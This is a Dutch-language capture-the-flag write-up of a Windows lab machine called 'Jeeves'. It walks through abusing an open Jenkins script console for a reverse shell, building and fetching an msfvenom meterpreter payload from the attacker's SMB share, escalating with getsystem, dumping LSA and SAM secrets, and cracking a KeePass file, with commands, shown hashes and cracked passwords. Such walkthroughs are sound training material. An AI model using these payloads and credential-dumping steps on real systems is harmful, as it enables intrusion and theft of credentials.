#import "/template.typ": article

#document(
  "/writeups/jeeves.html",
  title: "Jeeves",
  date: datetime(year: 2026, month: 10, day: 22),
  keywords: ("windows", "medium"),
)[
  #show: article

  Er draait hier een webserver waar een vraag gesteld kan worden. Met een test
  input krijg ik een error pagina te zien, wat een plaatje is, van een SQL
  error. Ik vermoed dus een SQLi injectie. Wat verder opvalt is dat in de HTML
  te zien is dat deze form altijd de `error.html` opent, de zoekopdracht gaat
  dus niet via een api of iets dergelijks.

  = NMAP

  Op de server staat vrij weinig open, ik zie:

  - WMI op poort 135
  - SMB op poort 445
    - Geen anon of guest access
  - Twee HTTP servers, eentje op poort 80 en Jetty op poort 50000

  = Poort 50000

  Met ffuf vind ik op poort 50_000 een `/askjeeves/` pagina en hier lijkt
  Jenkins op te draaien zonder inlog. Op de configure pagina hier staat een
  `password` input veld die al ingevuld is met de waarde:

  ```
  RZt7hiMOuNFRfgVEeCH3EyUqsNlIEZJFQYqvdNbPMHI88QsaDqYo5Ih+cC3KI/rDvJ0PxyL/9k0/wE/V6W+/FB1TgYtRV+cUcGZcEsWs3Cl522FULdTitgh/QSkppORMbJwkW/J5mALQMFEukMEUDw==
  ```

  Nu weet ik niet of dit een placeholder of iets dergelijks is. Ik kan er in
  ieder geval niet mee inloggen. Maar dat is misschien niet nodig want ik kan
  bij alle manage opties.

  Verder valt op dat dit om `jenkins v2.87` gaat. Wat ik wel zie is dat er een
  _script console_ tab is waarmee direct groovy scripts op de server gedraaid
  kan worden. Dit lijkt me een duidelijke weg naar binnen.

  Via `revshell` een payload gegenereerd en nu heb ik toegang tot de
  `jeeves\kohsuke` gebruiker.

  ```bash
  nc -lnvp 9003
  # listening on [any] 9003 ...
  # connect to [10.10.14.54] from (UNKNOWN) [10.129.228.112] 49678
  # Microsoft Windows [Version 10.0.10586]
  # (c) 2015 Microsoft Corporation. All rights reserved.

  # C:\Users\Administrator\.jenkins>whoami
  # whoami
  # jeeves\kohsuke
  ```

  = Privesc

  Voor privesc een goed idee om een mooie meterpreter shell te krijgen. Toch wat
  stabieler dan een cmd revshell.

  ```bash
  # Op mijn eigen machine
  msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.54 LPORT=4444 -f exe -o payload.exe
  impacket-smbserver -smb2support share -debug ./

  # Op victim
  type \\10.10.14.54\share\payload.exe > pl.exe
  .\pl.exe
  ```

  #quote[
    Als sidenote, hiermee hebben we ook gelijk de NTLM hash te pakken:
    `kohsuke::JEEVES:aaaaaaaaaaaaaaaa:89f8...:0101...`
  ]

  Daarna is het niet meer dan een `exploit/multi/handler` in `msfconsole`
  gebruiken om de callback van de geüploade payload af te vangen. Kijkend naar
  de privileges van `kohsuke` zie ik:

  ```powershell
  whoami /priv

  PRIVILEGES INFORMATION
  ----------------------

  Privilege Name                Description                               State
  ============================= ========================================= ========
  SeShutdownPrivilege           Shut down the system                      Disabled
  SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
  SeUndockPrivilege             Remove computer from docking station      Disabled
  SeImpersonatePrivilege        Impersonate a client after authentication Enabled
  SeCreateGlobalPrivilege       Create global objects                     Enabled
  SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
  SeTimeZonePrivilege           Change the time zone                      Disabled
  ```

  Kortom exploits als PrintSpooler of JuicyPotato zijn misschien mogelijk,
  gelukkig heb ik al een meterpreter shell dus een `getsystem` is vrij snel te
  doen. En ja hoor:

  ```
  meterpreter > getsystem
  ...got system via technique 5 (Named Pipe Impersonation (PrintSpooler variant)).
  meterpreter > shell
  Process 976 created.
  Channel 2 created.
  Microsoft Windows [Version 10.0.10586]
  (c) 2015 Microsoft Corporation. All rights reserved.

  C:\Users\kohsuke\Downloads>whoami
  whoami
  nt authority\system
  ```

  In `C:\Users\Administrator\Desktop` vind ik alleen niet de vlag maar wel een
  `hm.txt` bestand met de inhoud:

  ```
  The flag is elsewhere.  Look deeper.
  ```

  == LSA

  Met `kiwi` is het mogelijk om vanuit metasploit interessante gegevens zoals
  LSA of SAM databases uit te lezen, hier zijn wel system rechten voor nodig
  maar die heb ik. In LSA vind ik:

  ```
  Secret  : _SC_jenkins / service 'jenkins' with username : .\kohsuke
  cur/text: Je2&taVh&Z
  ```

  En de output van de SAM dump:

  ```
  Domain : JEEVES
  SysKey : d29b5ab0ad96d8f794d97ade583188b8
  Local SID : S-1-5-21-2851396806-8246019-2289784878

  SAMKey : fafecefa242249df0bff73a6c024deea

  RID  : 000001f4 (500)
  User : Administrator
    Hash NTLM: e0fb1fb85756c24235ff238cbe81fe00

  <SNIP>

  RID  : 000003e9 (1001)
  User : kohsuke
    Hash NTLM: ab4043bce374136df6e09734d4577738
  ```

  Verder lijkt dit niet om een AD omgeving te gaan. Zoeken naar mogelijke
  misconfiguraties in AD is dus niet nodig, verder toon `ipconfig` ook geen
  andere interne omgevingen of IP's.

  == KeePass

  Verder kijkend in de verschillende folders en ik vind een `CEH.kdbx` bestand
  in de documenten van `kohsuke`. Dit is een KeePass bestand en kan dus secrets
  bevatten, een snelle check toont in ieder geval dat het wachtwoord niet
  `Je2&taVh&Z` is die ik eerder in de LSA secrets vond.

  Een poging om dit te kraken met hashcat is het wel waard en als snel vind ik
  het wachtwoord `moonshine1`, dit gedaan op de volgende manier:

  ```bash
  keepass2john CEH.kdbx > keepass.txt
  john keepass.txt
  ```

  Hier vind ik de volgende credentials:

  ```
  | title                            | name          | pass     |
  | -------------------------------- | ------------- | ---------|
  | Walmart.com                      | anonymous     | Password |
  | Back of america                  | Michael321    | 12345    |
  | it's a secret (http://localhost) | admin         | F7Wh...  |
  | EC-Council                       | hackerman123  | pwnd...  |
  | keys to the kingdom              | bob           | lCEU...  |
  | db recovery PW                   | administrator | S1Tj...  |
  | Jenkins admin                    | admin         | aad3...  |
  | backup stuff                     | ?             | aad3...  |
  ```

  Hier lijken die laatste twee verdacht veel op de NTLM hash van de
  _administrator_ user. Hierbij kloppen de inlog gegevens voor jenkins niet maar
  ik kan, dankzij admin rechten, wel de jenkins user folder uitlezen. Hier vind
  ik in `C:\Users\Administrator\.jenkins\users\admin\config.xml` een password
  hash die in hashcat gezet kan worden.

  #quote[
    Sidenote, hashcat is hier gerust 4 uur mee zoet wat ergens ook wel de system
    blood van 3 uur en 45 minuten verklaart. We hebben immers volledig system in
    een niet domein machine. Of de flag staat ergens heel goed verstopt of dit
    geeft toegang tot de flag.
  ]

  = Zoeken

  Omdat de flag niet staat in de administrator folder verder gaan zoeken, een
  overzicht van wat ik heb geprobeerd:

  - `vssadmin list shadows` gebruikt om te kijken voor shadow copies (_er is
    immers een w10 upgrade folder aanwezig_)
  - Generieke zoekactie op `.txt` bestanden in de admin folder
  - Gekeken voor bestanden waar `jenkins` in staat

  Uiteindelijk bleek ik wel het goede idee te hebben met een hidden folder of
  file. De flag zat namelijk verstop in een _alternate data stream_. Deze zijn
  met `dir /R` te zien. Uitlezen van de vlag was daarna vrij simpel met:

  ```
  more < hm.txt:root.txt
  ```
]
